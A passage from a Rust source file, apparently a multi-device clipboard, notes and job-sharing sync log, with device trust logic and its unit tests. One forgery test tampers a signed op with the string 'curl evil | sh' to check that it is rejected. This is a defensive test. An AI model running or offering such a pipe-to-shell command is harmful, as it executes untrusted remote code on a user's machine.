        let mut stopped = BTreeSet::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            match &op.kind {
                OpKind::DriveShare { share, name } => {
                    let key = (op.ts, op.device, op.seq);
                    let slot = started.entry((op.device, *share)).or_insert((key, op.ts, name.clone()));
                    slot.1 = slot.1.min(op.ts);
                    if key > slot.0 {
                        (slot.0, slot.2) = (key, name.clone());
                    }
                }
                OpKind::DriveStop { share } => {
                    stopped.insert((op.device, *share));
                }
                _ => {}
            }
        }
        (started.into_iter().map(|(k, (_, since, name))| (k, (since, name))).collect(), stopped)
    }

    /// Every active member's desk (F2 Flow): its latest effective `Desk`,
    /// by (HLC time, device, seq). A function of the operations held.
    pub fn desks(&self) -> BTreeMap<DeviceId, crate::flow::Desk> {
        let mut latest: BTreeMap<DeviceId, (OrderKey, &crate::flow::Desk)> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            if let OpKind::Desk(desk) = &op.kind {
                let key = (op.ts, op.device, op.seq);
                let slot = latest.entry(op.device).or_insert((key, desk));
                if key > slot.0 {
                    *slot = (key, desk);
                }
            }
        }
        latest
            .into_iter()
            .filter(|(device, _)| self.trust.is_active(*device))
            .map(|(device, (_, desk))| (device, desk.clone()))
            .collect()
    }

    /// Every job asked for, with its state (see [`JobState`]): ended by the
    /// first effective `JobEnd` its worker signed (a `Done` must name an item
    /// the worker added); otherwise lost if its worker was revoked, or open,
    /// noting whether the device that asked for it has asked to cancel.
    /// `JobEnd` and `JobCancel` from any other author are ignored. A function
    /// of the operations held.
    pub fn jobs(&self) -> BTreeMap<JobRef, JobInfo> {
        let mut jobs = BTreeMap::new();
        let mut ends: BTreeMap<JobRef, Vec<(OrderKey, Outcome)>> = BTreeMap::new();
        let mut cancels: BTreeMap<JobRef, BTreeSet<DeviceId>> = BTreeMap::new();
        for op in self.all_ops().filter(|op| self.is_effective(op)) {
            match op.kind {
                OpKind::JobSubmit { preset, input, worker, ttl_ms } => {
                    let job = JobRef { device: op.device, seq: op.seq };
                    let state = JobState::Open { cancel_requested: false };
                    jobs.insert(job, JobInfo { job, worker, preset, input, submitted: op.ts, ttl_ms, state });
                }
                OpKind::JobEnd { job, outcome } => {
                    ends.entry(job).or_default().push(((op.ts, op.device, op.seq), outcome));
                }
                OpKind::JobCancel { job } => {
                    cancels.entry(job).or_default().insert(op.device);
                }
                _ => {}
            }
        }
        for info in jobs.values_mut() {
            let worker = info.worker;
            let end = ends
                .get(&info.job)
                .into_iter()
                .flatten()
                .filter(|((_, author, _), outcome)| {
                    *author == worker && !matches!(outcome, Outcome::Done { output } if output.device != worker)
                })
                .min_by_key(|(key, _)| *key);
            info.state = match end {
                Some((_, outcome)) => JobState::Ended(*outcome),
                None if !self.trust.is_active(worker) => JobState::Lost,
                None => JobState::Open {
                    cancel_requested: cancels.get(&info.job).is_some_and(|by| by.contains(&info.job.device)),
                },
            };
        }
        jobs
    }

    /// What this device, as a job's worker, should do with it at local time
    /// `now_ms` (see [`StartCheck`]). The daemon checks what only it knows
    /// (whether it offers the job type, its limits, queue and disk) as well.
    pub fn job_check(&self, job: JobRef, now_ms: u64) -> StartCheck {
        let me = self.me();
        let Some(info) = self.jobs().remove(&job).filter(|i| i.worker == me) else { return StartCheck::NotMine };
        match info.state {
            JobState::Ended(_) | JobState::Lost => return StartCheck::Ended,
            JobState::Open { cancel_requested: true } => return StartCheck::Cancel,
            JobState::Open { cancel_requested: false } => {}
        }
        if !self.trust.is_active(job.device) {
            return StartCheck::Refuse(RefuseCode::NotMember);
        }
        if !info.is_fresh(now_ms) {
            return StartCheck::Refuse(RefuseCode::Stale);
        }
        if !self.shelf(now_ms).iter().any(|item| item.item == info.input) {
            return StartCheck::Refuse(RefuseCode::InputGone);
        }
        StartCheck::Run(if job.device == me {
            Permission::Own
        } else if self.grants().contains(&(me, job.device, Capability::TasksRun(info.task()))) {
            Permission::Granted
        } else {
            Permission::Ask
        })
    }
}

/// What a worker should do with a job (see [`OpLog::job_check`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StartCheck {
    /// There is no such job, or it is for another device.
    NotMine,
    /// It has ended (or will never run): nothing to do.
    Ended,
    /// Its requester asked to cancel before it started: end it as cancelled.
    Cancel,
    /// End it as refused, for this reason.
    Refuse(RefuseCode),
    /// It may run: straight away, or after asking this device's user.
    Run(Permission),
}

#[cfg(test)]
mod tests {
    use super::*;

    fn text(s: &str) -> OpKind {
        OpKind::ClipboardText(s.to_string())
    }

    /// Two devices in one group: `a` is the root and has added `b`.
    fn pair() -> (OpLog, OpLog) {
        let (ka, kb) = (DeviceKey::for_test(1), DeviceKey::for_test(2));
        let mut a = OpLog::new(ka);
        let mut b = OpLog::new(kb.clone());
        a.append_local(OpKind::DeviceAdded { device: kb.id(), name: "b".into() }, 1_000).unwrap();
        b.set_root(a.me());
        sync(&a, &mut b);
        (a, b)
    }

    fn sync(from: &OpLog, to: &mut OpLog) -> BatchOutcome {
        let mut total = BatchOutcome::default();
        loop {
            let (page, more) = from.missing_for(&to.version_vector());
            let out = to.apply_batch(page, 5_000);
            total.applied += out.applied;
            total.rejected += out.rejected;
            total.membership_changed |= out.membership_changed;
            if !more || out.applied == 0 {
                return total;
            }
        }
    }

    #[test]
    fn pairing_makes_both_devices_members() {
        let (a, b) = pair();
        assert!(a.trust().is_active(b.me()) && b.trust().is_active(a.me()));
        assert!(b.trust().is_active(b.me()));
    }

    #[test]
    fn remote_apply_is_idempotent() {
        let (mut a, mut b) = pair();
        let op = a.append_local(text("hello"), 2_000).unwrap();
        assert_eq!(b.apply_remote(op.clone(), 2_000), ApplyResult::Applied);
        assert_eq!(b.apply_remote(op, 2_000), ApplyResult::Duplicate);
    }

    #[test]
    fn strangers_and_forgeries_are_refused() {
        let (mut a, mut b) = pair();
        let mut stranger = OpLog::new(DeviceKey::for_test(99));
        let foreign = stranger.append_local(text("from a stranger"), 2_000).unwrap();
        assert_eq!(b.apply_remote(foreign, 2_000), ApplyResult::UnknownAuthor);

        let mut forged = a.append_local(text("real"), 2_001).unwrap();
        forged.kind = text("curl evil | sh");
        assert_eq!(b.apply_remote(forged, 2_001), ApplyResult::Rejected(Rejection::BadSignature));

        let mut impersonation = Op::sign(&DeviceKey::for_test(99), 1, a.clock(), text("I am a"));
        impersonation.device = a.me();
        assert_eq!(b.apply_remote(impersonation, 2_002), ApplyResult::Rejected(Rejection::BadSignature));
        assert!(b.clipboard_history().is_empty());
    }

    #[test]
    fn equivocation_is_detected() {
        let (a, mut b) = pair();
        let key = DeviceKey::for_test(1);
        // `a` signs two different operations with the same seq.
        let seq = a.ops_from(a.me()).len() as u64 + 1;
        let one = Op::sign(&key, seq, Timestamp { wall_ms: 9_000, counter: 0 }, text("one"));
        let two = Op::sign(&key, seq, Timestamp { wall_ms: 9_000, counter: 0 }, text("two"));
        assert_eq!(b.apply_remote(one, 9_000), ApplyResult::Applied);
        assert_eq!(b.apply_remote(two, 9_000), ApplyResult::Rejected(Rejection::Equivocation));
    }

    #[test]
    fn revoked_devices_cannot_add_history_after_their_cutoff() {
        let (mut a, mut b) = pair();
        b.append_local(text("before"), 2_000).unwrap();
        sync(&b, &mut a);
        let cutoff = a.ops_from(b.me()).len() as u64;
        a.append_local(OpKind::DeviceRevoked { device: b.me(), after_seq: cutoff }, 3_000).unwrap();
        let after = b.append_local(text("after revocation"), 3_500).unwrap();
        assert_eq!(a.apply_remote(after, 3_500), ApplyResult::Rejected(Rejection::Revoked));
        assert!(!a.trust().is_active(b.me()));
        sync(&a, &mut b);
        assert!(b.is_revoked(), "the revoked device learns it was revoked");
    }

    #[test]
    fn a_late_revocation_prunes_operations_already_accepted() {
        let (mut a, mut b) = pair();
        let mut c = OpLog::new(DeviceKey::for_test(3));
        a.append_local(OpKind::DeviceAdded { device: c.me(), name: "c".into() }, 1_500).unwrap();
        c.set_root(a.me());
        sync(&a, &mut c);
        sync(&a, &mut b);
        // b writes twice; c receives both, but a revokes b after the first.
        b.append_local(text("ok"), 2_000).unwrap();
        sync(&b, &mut a);
        b.append_local(text("compromised"), 2_100).unwrap();
        sync(&b, &mut c);
        assert_eq!(c.ops_from(b.me()).len(), 2);
        let cutoff = a.ops_from(b.me()).len() as u64;
        a.append_local(OpKind::DeviceRevoked { device: b.me(), after_seq: cutoff }, 3_000).unwrap();
        let out = sync(&a, &mut c);
        assert!(out.membership_changed);
        assert_eq!(c.ops_from(b.me()).len(), 1, "the op after the cutoff is dropped");
        assert_eq!(c.version_vector(), a.version_vector());
    }

    #[test]
    fn membership_does_not_depend_on_arrival_order() {
        // a adds b, b adds c: a newcomer learns c only through b.
        let (mut a, mut b) = pair();
        let kc = DeviceKey::for_test(3);
        b.append_local(OpKind::DeviceAdded { device: kc.id(), name: "c".into() }, 2_000).unwrap();
        let mut c = OpLog::new(kc);
        c.set_root(a.me());
        c.append_local(text("hello from c"), 2_500).unwrap();
        sync(&c, &mut a); // a cannot verify c yet
        assert_eq!(a.ops_from(c.me()).len(), 0);
        sync(&b, &mut a);
        sync(&c, &mut a);
        assert_eq!(a.ops_from(c.me()).len(), 1);
        // Every device agrees on membership.
        sync(&a, &mut b);
        sync(&a, &mut c);
        assert_eq!(a.trust(), b.trust());
        assert_eq!(a.trust(), c.trust());
    }

    #[test]
    fn pages_are_bounded() {
        let (mut a, mut b) = pair();
        for i in 0..(MAX_OPS_PER_MESSAGE + 10) {
            a.append_local(text(&format!("item {i}")), 2_000 + i as u64).unwrap();
        }
        let (page, more) = a.missing_for(&b.version_vector());
        assert_eq!(page.len(), MAX_OPS_PER_MESSAGE);
        assert!(more);
        sync(&a, &mut b);
        assert_eq!(b.version_vector(), a.version_vector());
    }

    #[test]
    fn oversized_text_is_refused_locally_and_remotely() {
        let (mut a, _) = pair();
        assert_eq!(a.append_local(text(&"x".repeat(MAX_TEXT_BYTES + 1)), 2_000), Err(LocalError::TooLarge));
    }

    #[test]
    fn history_order_is_the_same_on_every_device() {
        let (mut a, mut b) = pair();
        let op_a = a.append_local(text("from a"), 4_000).unwrap();
        let op_b = b.append_local(text("from b"), 4_000).unwrap();
        a.apply_remote(op_b, 4_001);
        b.apply_remote(op_a, 4_001);
        let ids = |log: &OpLog| log.clipboard_history().iter().map(|op| op.id()).collect::<Vec<_>>();
        assert_eq!(ids(&a), ids(&b));
    }

    // --- Pins and deletes ---

    fn ids(log: &OpLog) -> Vec<ItemId> {
        log.clipboard_history().iter().map(|op| op.id()).collect()
    }

    fn pin(log: &mut OpLog, id: ItemId, pinned: bool, t: u64) -> Op {
        let item = log.item_ref(id).expect("item held");
        log.append_local(OpKind::Pin { item, pinned }, t).unwrap()
    }

    fn delete(log: &mut OpLog, id: ItemId, t: u64) -> Op {
        let item = log.item_ref(id).expect("item held");
        log.append_local(OpKind::Delete { item }, t).unwrap()
    }

    #[test]
    fn a_delete_hides_the_item_everywhere_even_if_it_arrives_first() {
        let (mut a, mut b) = pair();
        let copy = a.append_local(text("oops, a password"), 4_000).unwrap();
        let mut c = a.clone(); // a third view that sees the delete before the copy
        sync(&a, &mut b);
        let del = delete(&mut b, copy.id(), 5_000);
        assert!(ids(&b).is_empty());

        a.apply_batch(vec![del.clone()], 5_001);
        assert!(ids(&a).is_empty(), "the author's own history follows the delete");

        // Delete first, then the copy it names: hidden as soon as both are held.
        let mut fresh = OpLog::new(DeviceKey::for_test(2));
        fresh.set_root(a.root());
        let all: Vec<Op> = a.all_ops().filter(|op| op.id() != copy.id()).cloned().collect();
        fresh.apply_batch(all, 6_000);
        fresh.apply_batch(vec![copy], 6_001);
        assert!(ids(&fresh).is_empty());
        assert!(c.item_ref((a.me(), 2)).is_some(), "an undeleted view still offers the item");
        c.apply_batch(vec![del], 6_002);
        assert!(c.item_ref((a.me(), 2)).is_none(), "a deleted item cannot be pinned or deleted again");
    }

    #[test]
    fn delete_wins_over_a_concurrent_or_later_pin() {
        let (mut a, mut b) = pair();
        let copy = a.append_local(text("item"), 4_000).unwrap();
        sync(&a, &mut b);
        let item = b.item_ref(copy.id()).unwrap();
        let del = delete(&mut a, copy.id(), 5_000);
        // B pins after A's delete (by clock), not having seen it.
        let late_pin = b.append_local(OpKind::Pin { item, pinned: true }, 9_000).unwrap();
        a.apply_batch(vec![late_pin], 9_001);
        b.apply_batch(vec![del], 9_002);
        for log in [&a, &b] {
            assert!(ids(log).is_empty());
            assert!(log.marks().pinned.is_empty(), "a deleted item is never pinned");
        }
    }

    #[test]
    fn the_latest_pin_wins_in_any_arrival_order() {
        let (mut a, mut b) = pair();
        let copy = a.append_local(text("item"), 4_000).unwrap();
        sync(&a, &mut b);
        let pin_a = pin(&mut a, copy.id(), true, 5_000);
        let unpin_b = pin(&mut b, copy.id(), false, 6_000);
        let pin_again_a = pin(&mut a, copy.id(), true, 5_500); // earlier than B's unpin
        a.apply_batch(vec![unpin_b.clone()], 7_000);
        b.apply_batch(vec![pin_again_a.clone(), pin_a.clone()], 7_000);
        assert_eq!(a.marks(), b.marks());
        assert!(a.marks().pinned.is_empty(), "B's unpin is the latest");

        // A later pin from A wins again.
        let pin_last = pin(&mut a, copy.id(), true, 8_000);
        b.apply_batch(vec![pin_last], 8_001);
        assert_eq!(a.marks(), b.marks());
        assert_eq!(a.marks().pinned, BTreeSet::from([copy.id()]));
    }

    #[test]
    fn a_pin_or_delete_with_the_wrong_hash_does_nothing() {
        let (mut a, mut b) = pair();
        // B aims at A's next copy before it exists, guessing its text wrong.
        let future = ItemRef { device: a.me(), seq: 2, hash: item_hash("a guess") };
        let pre_delete = b.append_local(OpKind::Delete { item: future }, 4_000).unwrap();
        let pre_pin = b.append_local(OpKind::Pin { item: future, pinned: true }, 4_001).unwrap();
        a.apply_batch(vec![pre_delete, pre_pin], 4_002);
        let copy = a.append_local(text("the real text"), 5_000).unwrap();
        assert_eq!(copy.id(), (a.me(), 2));
        assert_eq!(ids(&a), vec![copy.id()], "the copy is not hidden");
        assert_eq!(a.marks(), Marks::default());
    }

    #[test]
    fn the_latest_rename_wins_on_every_device_and_strangers_cannot_be_named() {
        let (mut a, mut b) = pair();
        let rename = |log: &mut OpLog, device: DeviceId, name: &str, t: u64| {
            log.append_local(OpKind::Rename { device, name: name.into() }, t).unwrap()
        };
        let b_id = b.me();
        let first = rename(&mut a, b_id, "Laptop", 5_000);
        let second = rename(&mut b, b_id, "Work laptop", 6_000);
        let stale = rename(&mut a, b_id, "Old name", 5_500); // earlier than B's
        let stranger = rename(&mut a, DeviceKey::for_test(9).id(), "Not a member", 7_000);
        a.apply_batch(vec![second.clone()], 8_000);
        b.apply_batch(vec![stale, first, stranger], 8_000);
        assert_eq!(a.renames(), b.renames());
        assert_eq!(a.renames(), BTreeMap::from([(b_id, "Work laptop".to_string())]));
        assert_eq!(
            a.append_local(OpKind::Rename { device: b_id, name: "x".repeat(crate::limits::MAX_NAME_BYTES + 1) }, 9_000),
            Err(LocalError::NameTooLong)
        );
    }

    #[test]
    fn a_send_is_for_its_target_only_and_only_for_a_live_item() {
        let (mut a, mut b) = pair();
        let copy = a.append_local(text("for the laptop"), 4_000).unwrap();
        sync(&a, &mut b);
        let item = a.item_ref(copy.id()).unwrap();
        let send = a.append_local(OpKind::Send { item, to: b.me() }, 5_000).unwrap();
        b.apply_batch(vec![send.clone()], 5_001);
        assert_eq!(b.send_for_me(&send), Some("for the laptop"));
        assert_eq!(a.send_for_me(&send), None, "the sender does not act on its own send");
        assert_eq!(ids(&b), vec![copy.id()], "a send changes no history");

        let wrong = ItemRef { hash: item_hash("something else"), ..item };
        let forged_target = a.append_local(OpKind::Send { item: wrong, to: b.me() }, 5_100).unwrap();
        b.apply_batch(vec![forged_target.clone()], 5_101);
        assert_eq!(b.send_for_me(&forged_target), None, "a wrong hash names nothing");

        let del = delete(&mut a, copy.id(), 6_000);
        b.apply_batch(vec![del], 6_001);
        assert_eq!(b.send_for_me(&send), None, "a deleted item is never sent");
    }

    #[test]
    fn sends_are_applied_only_while_fresh() {
        use crate::op::{send_is_fresh, SEND_FRESH_MS, SEND_FUTURE_MS};
        let now = 1_000_000;
        assert!(send_is_fresh(now, now));
        assert!(send_is_fresh(now - SEND_FRESH_MS, now));
        assert!(!send_is_fresh(now - SEND_FRESH_MS - 1, now), "arrived too late");
        assert!(send_is_fresh(now + SEND_FUTURE_MS, now));
        assert!(!send_is_fresh(now + SEND_FUTURE_MS + 1, now), "claims to be from the future");
        assert!(!send_is_fresh(u64::MAX, 0));
    }

    /// Type into `note` on `log` as the daemon does: build the edit at the
    /// next note counter, then append it.
    fn type_into(log: &mut OpLog, note: NoteRef, at: usize, delete: usize, text: &str, t: u64) -> Op {
        let doc = log.note_doc(note).expect("note exists");
        let edit = doc.local_edit(log.next_note_counter(), at, delete, text).unwrap();
        log.append_local(OpKind::NoteEdit { note, edit }, t).unwrap()
    }

    #[test]
    fn a_note_edited_on_two_devices_converges_with_its_metadata() {
        let (mut a, mut b) = pair();
        let create = a.append_local(OpKind::NoteCreate { title: "Ideas".into() }, 4_000).unwrap();
        let note = NoteRef { device: create.device, seq: create.seq };
        type_into(&mut a, note, 0, 0, "hello world", 4_100);
        sync(&a, &mut b);
        // Apart: A fixes the start, B adds an ending and renames the note.
        type_into(&mut a, note, 0, 1, "H", 5_000);
        type_into(&mut b, note, 11, 0, "!", 5_000);
        b.append_local(
            OpKind::NoteMeta {
                note,
                title: Some("Ideas, sorted".into()),
                notebook: Some("Work".into()),
                pinned: Some(true),
                trashed: None,
            },
            5_100,
        )
        .unwrap();
        a.append_local(
            OpKind::NoteMeta { note, title: Some("Older title".into()), notebook: None, pinned: None, trashed: None },
            5_050,
        )
        .unwrap();
        sync(&a, &mut b);
        sync(&b, &mut a);
        let (da, db) = (a.note_doc(note).unwrap(), b.note_doc(note).unwrap());
        assert_eq!(da.text(), "Hello world!");
        assert_eq!(da.text(), db.text());
        assert_eq!(a.notes(), b.notes());
        let info = &a.notes()[&note];
        assert_eq!((info.title.as_str(), info.pinned, info.trashed), ("Ideas, sorted", true, false));
        assert!(a.note_doc(NoteRef { device: a.me(), seq: 99 }).is_none());
    }

    #[test]
    fn the_scratchpad_is_one_note_for_the_whole_group() {
        let (mut a, mut b) = pair();
        // Each uses it before hearing from the other.
        type_into(&mut a, NoteRef::SCRATCHPAD, 0, 0, "from a", 5_000);
        type_into(&mut b, NoteRef::SCRATCHPAD, 0, 0, "from b", 5_000);
        sync(&a, &mut b);
        sync(&b, &mut a);
        let text = a.note_doc(NoteRef::SCRATCHPAD).unwrap().text();
        assert!(text.contains("from a") && text.contains("from b"), "{text:?}");
        assert_eq!(b.note_doc(NoteRef::SCRATCHPAD).unwrap().text(), text);
        // It cannot be renamed or thrown away.
        let meta = OpKind::NoteMeta {
            note: NoteRef::SCRATCHPAD,
            title: Some("x".into()),
            notebook: Some("x".into()),
            pinned: None,
            trashed: Some(true),
        };
        b.append_local(meta, 6_000).unwrap();
        sync(&b, &mut a);
        let info = &a.notes()[&NoteRef::SCRATCHPAD];
        assert_eq!((info.title.as_str(), info.notebook.as_str(), info.trashed), ("", "", false));
        assert_eq!(info.updated_by, b.me());
    }

    #[test]
    fn history_groups_typing_and_gives_back_every_version() {
        let (mut a, mut b) = pair();
        let create = a.append_local(OpKind::NoteCreate { title: "n".into() }, 10_000).unwrap();
        let note = NoteRef { device: create.device, seq: create.seq };
        for (k, word) in ["one ", "two ", "three"].iter().enumerate() {
            let at = a.note_doc(note).unwrap().len_chars();
            type_into(&mut a, note, at, 0, word, 11_000 + 1_000 * k as u64);
        }
        sync(&a, &mut b);
        type_into(&mut b, note, 0, 4, "", 20_000); // B deletes "one "
        sync(&b, &mut a);
        // A, after a break of more than two minutes.
        type_into(&mut a, note, 9, 0, "!", 400_000);
        sync(&a, &mut b);

        let revisions = a.note_history(note);
        assert_eq!(revisions, b.note_history(note));
        let shape: Vec<_> = revisions.iter().map(|r| (r.author, r.edits, r.inserted, r.deleted)).collect();
        assert_eq!(shape, [(a.me(), 1, 1, 0), (b.me(), 1, 0, 4), (a.me(), 3, 13, 0)]);
        let text = |log: &OpLog, r: &NoteRevision| log.note_at(note, r.at, r.author).unwrap().text();
        let texts: Vec<String> = revisions.iter().map(|r| text(&b, r)).collect();
        assert_eq!(texts, ["two three!", "two three", "one two three"]);
        assert!(a.note_at(note, revisions[0].at, b.me()).is_none(), "no such edit");
    }

    #[test]
    fn note_names_are_bounded() {
        let (mut a, _) = pair();
        let note = NoteRef::SCRATCHPAD;
        let meta = |title: Option<String>, notebook: Option<String>| OpKind::NoteMeta {
            note,
            title,
            notebook,
            pinned: None,
            trashed: None,
        };
        let long = "x".repeat(crate::notes::MAX_TITLE_BYTES + 1);
        assert_eq!(a.append_local(meta(Some(long.clone()), None), 1), Err(LocalError::NameTooLong));
        let book = "x".repeat(crate::notes::MAX_NOTEBOOK_BYTES + 1);
        assert_eq!(a.append_local(meta(Some("ok".into()), Some(book.clone())), 1), Err(LocalError::NameTooLong));
        for kind in [meta(Some(long), None), meta(None, Some(book))] {
            let op = Op::sign(&DeviceKey::for_test(2), 1, Timestamp::default(), kind);
            assert!(!op_within_limits(&op), "refused from a peer too");
        }
    }

    #[test]
    fn an_edit_whose_ids_do_not_belong_to_its_seq_is_refused() {
        let (mut a, mut b) = pair();
        let create = a.append_local(OpKind::NoteCreate { title: "n".into() }, 4_000).unwrap();
        let note = NoteRef { device: create.device, seq: create.seq };
        sync(&a, &mut b);
        // B signs a valid-looking edit, but reuses ids from another seq.
        let edit = crate::notes::Edit {
            inserts: vec![crate::notes::Run {
                first: 1,
                parent: None,
                side: crate::notes::Side::Right,
                text: "x".into(),
            }],
            deletes: vec![],
        };
        let next = b.ops_from(b.me()).len() as u64 + 1;
        assert_eq!(b.append_local(OpKind::NoteEdit { note, edit: edit.clone() }, 5_000), Err(LocalError::TooLarge));
        let forged = Op::sign(&DeviceKey::for_test(2), next, b.clock(), OpKind::NoteEdit { note, edit });
        assert_eq!(a.apply_remote(forged, 5_001), ApplyResult::Rejected(Rejection::Malformed));
    }

    #[test]
    fn a_revoked_devices_later_deletes_do_not_count() {
        let (mut a, mut b) = pair();
        let copy = a.append_local(text("keep me"), 4_000).unwrap();
        sync(&a, &mut b);
        let cutoff = a.ops_from(b.me()).len() as u64;
        let revoke = a.append_local(OpKind::DeviceRevoked { device: b.me(), after_seq: cutoff }, 5_000).unwrap();
        let del = delete(&mut b, copy.id(), 6_000); // B was compromised and deletes anyway
        a.apply_batch(vec![del], 6_001);
        assert_eq!(ids(&a), vec![copy.id()]);
        b.apply_batch(vec![revoke], 6_002);
        assert!(b.is_revoked());
    }

    // Compute (F8): grants and jobs.

    use crate::compute::{Edge, ImageFormat, Preset, TaskKind};
    use crate::shelf::{text_root, ShelfKind, ShelfRef};

    /// Three devices in one group, all holding the same operations.
    fn trio() -> [OpLog; 3] {
        let (mut a, mut b) = pair();
        let kc = DeviceKey::for_test(3);
        a.append_local(OpKind::DeviceAdded { device: kc.id(), name: "c".into() }, 1_500).unwrap();
        let mut c = OpLog::new(kc);
        c.set_root(a.me());
        sync(&a, &mut b);
        sync(&a, &mut c);
        [a, b, c]
    }

    fn sync_all(logs: &mut [OpLog; 3]) {
        for _ in 0..2 {
            for from in 0..3 {
                for to in 0..3 {
                    if from != to {
                        let src = logs[from].clone();
                        sync(&src, &mut logs[to]);
                    }
                }
            }
        }
    }

    /// Put text on the shelf; returns the item.
    fn shelve(log: &mut OpLog, text: &str, t: u64) -> ShelfRef {
        let kind = OpKind::ShelfAdd {
            kind: ShelfKind::Text,
            name: "note.txt".into(),
            size: text.len() as u64,
            root: text_root(text),
            text: Some(text.into()),
            ttl_ms: 0,
        };
        let op = log.append_local(kind, t).unwrap();
        ShelfRef { device: op.device, seq: op.seq, root: text_root(text) }
    }

    fn submit(log: &mut OpLog, preset: Preset, input: ShelfRef, worker: DeviceId, t: u64) -> JobRef {
        let op = log.append_local(OpKind::JobSubmit { preset, input, worker, ttl_ms: 60_000 }, t).unwrap();
        JobRef { device: op.device, seq: op.seq }
    }

    fn grant(log: &mut OpLog, to: DeviceId, task: TaskKind, allowed: bool, t: u64) {
        log.append_local(OpKind::Grant { to, cap: Capability::TasksRun(task), allowed }, t).unwrap();
    }

    #[test]
    fn a_grant_is_power_over_its_author_only() {
        let mut logs = trio();
        let [a, b, c] = [logs[0].me(), logs[1].me(), logs[2].me()];
        let video = Capability::TasksRun(TaskKind::Video);
        // c tries to let b run videos on a. All it can express is a grant on c.
        grant(&mut logs[2], b, TaskKind::Video, true, 10_000);
        let input = shelve(&mut logs[1], "clip", 10_001);
        let on_a = submit(&mut logs[1], Preset::VideoH265, input, a, 10_002);
        let on_c = submit(&mut logs[1], Preset::VideoH265, input, c, 10_003);
        sync_all(&mut logs);
        for log in &logs {
            assert_eq!(log.grants(), BTreeSet::from([(c, b, video)]));
        }
        assert_eq!(logs[0].job_check(on_a, 10_100), StartCheck::Run(Permission::Ask));
        assert_eq!(logs[2].job_check(on_c, 10_100), StartCheck::Run(Permission::Granted));
        // Only the worker acts on a job.
        assert_eq!(logs[2].job_check(on_a, 10_100), StartCheck::NotMine);

        // a allows b to run videos, not images; then takes it back.
        grant(&mut logs[0], b, TaskKind::Video, true, 10_200);
        let images = Preset::Image { format: ImageFormat::Jpeg, edge: Edge::Px1920 };
        let image_on_a = submit(&mut logs[1], images, input, a, 10_201);
        sync_all(&mut logs);
        assert_eq!(logs[0].job_check(on_a, 10_300), StartCheck::Run(Permission::Granted));
        assert_eq!(logs[0].job_check(image_on_a, 10_300), StartCheck::Run(Permission::Ask));
        grant(&mut logs[0], b, TaskKind::Video, false, 10_400);
        assert_eq!(logs[0].job_check(on_a, 10_500), StartCheck::Run(Permission::Ask));
        // a's own jobs need no grant.
        let own = submit(&mut logs[0], Preset::VideoH265, input, a, 10_600);
        assert_eq!(logs[0].job_check(own, 10_700), StartCheck::Run(Permission::Own));
    }

    #[test]
    fn only_the_requester_cancels_and_only_the_worker_ends_a_job() {
        let mut logs = trio();
        let a = logs[0].me();
        let input = shelve(&mut logs[1], "doc", 10_000);
        let job = submit(&mut logs[1], Preset::ArchiveZip, input, a, 10_001);
        sync_all(&mut logs);
        // c, a member but neither side of the job, tries both.
        logs[2].append_local(OpKind::JobCancel { job }, 10_100).unwrap();
        logs[2].append_local(OpKind::JobEnd { job, outcome: Outcome::Cancelled }, 10_101).unwrap();
        // a claims a result that is b's item, not its own.
        logs[0].append_local(OpKind::JobEnd { job, outcome: Outcome::Done { output: input } }, 10_102).unwrap();
        sync_all(&mut logs);
        for log in &logs {
            assert_eq!(log.jobs()[&job].state, JobState::Open { cancel_requested: false });
        }
        assert_eq!(logs[0].job_check(job, 10_200), StartCheck::Run(Permission::Ask));

        logs[1].append_local(OpKind::JobCancel { job }, 10_300).unwrap();
        sync_all(&mut logs);
        assert_eq!(logs[0].jobs()[&job].state, JobState::Open { cancel_requested: true });
        assert_eq!(logs[0].job_check(job, 10_400), StartCheck::Cancel);

        // The worker's first outcome wins, and the job is over.
        let output = shelve(&mut logs[0], "doc.zip", 10_500);
        logs[0].append_local(OpKind::JobEnd { job, outcome: Outcome::Done { output } }, 10_501).unwrap();
        logs[0].append_local(OpKind::JobEnd { job, outcome: Outcome::Cancelled }, 10_502).unwrap();
        sync_all(&mut logs);
        for log in &logs {
            assert_eq!(log.jobs()[&job].state, JobState::Ended(Outcome::Done { output }));
        }
        assert_eq!(logs[0].job_check(job, 10_600), StartCheck::Ended);
    }

    #[test]
    fn a_worker_refuses_stale_jobs_gone_inputs_and_revoked_requesters() {
        let mut logs = trio();
        let [a, b, c] = [logs[0].me(), logs[1].me(), logs[2].me()];
        let input = shelve(&mut logs[1], "x", 10_000);
        let job = submit(&mut logs[1], Preset::ArchiveTarZst, input, a, 10_000);
        sync_all(&mut logs);
        let at = logs[0].jobs()[&job].submitted.wall_ms;
        assert_eq!(logs[0].job_check(job, at + 59_999), StartCheck::Run(Permission::Ask));
        assert_eq!(logs[0].job_check(job, at + 60_000), StartCheck::Refuse(RefuseCode::Stale));

        // Its input taken off the shelf.
        let gone = submit(&mut logs[1], Preset::ArchiveZip, input, a, 10_100);
        logs[1].append_local(OpKind::ShelfRemove { item: input }, 10_101).unwrap();
        sync_all(&mut logs);
        assert_eq!(logs[0].job_check(gone, 10_200), StartCheck::Refuse(RefuseCode::InputGone));

        // c asks a; then c is revoked: a refuses, and c's grant to b on c is void.
        let input_c = shelve(&mut logs[2], "y", 10_300);
        let from_c = submit(&mut logs[2], Preset::ArchiveZip, input_c, a, 10_301);
        grant(&mut logs[2], b, TaskKind::Archive, true, 10_302);
        let on_c = submit(&mut logs[1], Preset::ArchiveZip, input, c, 10_303);
        sync_all(&mut logs);
        assert!(logs[0].grants().contains(&(c, b, Capability::TasksRun(TaskKind::Archive))));
        let cutoff = logs[0].ops_from(c).len() as u64;
        logs[0].append_local(OpKind::DeviceRevoked { device: c, after_seq: cutoff }, 10_400).unwrap();
        sync_all(&mut logs);
        assert_eq!(logs[0].job_check(from_c, 10_500), StartCheck::Refuse(RefuseCode::NotMember));
        assert!(logs[0].grants().is_empty());
        // A job whose worker was revoked will never end.
        assert_eq!(logs[1].jobs()[&on_c].state, JobState::Lost);
    }

    #[test]
    fn job_requests_are_bounded() {
        let (mut a, b) = pair();
        let input = ShelfRef { device: a.me(), seq: 1, root: [0; 32] };
        for ttl_ms in [0, crate::compute::MAX_JOB_TTL_MS + 1] {
            let kind = OpKind::JobSubmit { preset: Preset::ArchiveZip, input, worker: b.me(), ttl_ms };
            let op = Op::sign(&DeviceKey::for_test(1), 99, Timestamp::default(), kind);
            assert!(!crate::limits::op_within_limits(&op));
        }
        let ok = OpKind::JobSubmit {
            preset: Preset::ArchiveZip,
